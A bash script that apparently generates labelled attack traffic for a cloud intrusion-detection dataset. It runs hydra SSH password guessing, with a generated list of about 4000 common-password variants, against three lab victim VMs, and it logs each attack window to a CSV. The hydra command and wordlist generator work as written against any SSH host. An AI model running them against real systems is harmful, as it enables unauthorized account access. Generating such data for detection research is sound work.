#!/usr/bin/env bash
# Second, longer BruteForce session: run from YOUR attacker VM, ONLY against the three victim VMs you created.
# Low-rate SSH password guessing (hydra, 4 parallel tasks) against the lab account `labuser` - no flooding / DoS.
# Each victim gets its own window, all three in parallel; every window is appended to attack_schedule.csv.
# A larger guess list means many separate TCP connections, so the flow logs record many BruteForce flows
# (the first run's 56 guesses produced only ~30 flows per cloud).
#
# usage: VICTIMS="aws_pub:aws_priv azure_pub:azure_priv gcp_pub:gcp_priv" DURATION=1500 bash run_bruteforce.sh
set -euo pipefail
: "${VICTIMS:?set VICTIMS=\"pub:priv pub:priv ...\"}"
DURATION=${DURATION:-1500}                                     # seconds per victim (default 25 min)
ME=$(curl -4 -s ifconfig.me)
SCHED=attack_schedule.csv
[ -f $SCHED ] || echo "start_utc,end_utc,attacker_ip,victim_ip,class" > $SCHED
now() { date -u +%Y-%m-%dT%H:%M:%S; }

# ~4000 guesses: common words x suffixes; none can match the real password (cloud_init.sh sets a random 8-char hex one).
if [ ! -f guesses_long.txt ]; then
  for w in admin password letmein welcome qwerty dragon monkey master shadow sunshine princess football \
           baseball iloveyou trustno1 superman batman hello charlie donald login secret summer winter \
           spring autumn root toor ubuntu server cloud azure google amazon labuser test guest user; do
    for n in "" 1 12 123 1234 12345 01 007 2019 2020 2021 2022 2023 2024 2025 2026 ! @ \# 99 69 00 11 22 \
             33 44 55 66 77 88 321 111 999 2k 1! 123! @123 _1 .1 x xx abc; do
      echo "$w$n"; echo "${w^}$n"; done; done | sort -u > guesses_long.txt
fi
echo "$(wc -l < guesses_long.txt) guesses, ${DURATION}s per victim"

for v in $VICTIMS; do
  PUB=${v%%:*}; PRIV=${v##*:}
  (
    t0=$(now)
    timeout "$DURATION" hydra -l labuser -P guesses_long.txt -t 4 -W 1 -I ssh://"$PUB" >"hydra_$PUB.log" 2>&1 || true
    t1=$(now)
    echo "$t0,$t1,$ME,$PRIV,BruteForce" >> $SCHED
    echo "$PUB done $t0 -> $t1"
  ) &
done
wait
echo "done - schedule in $SCHED"
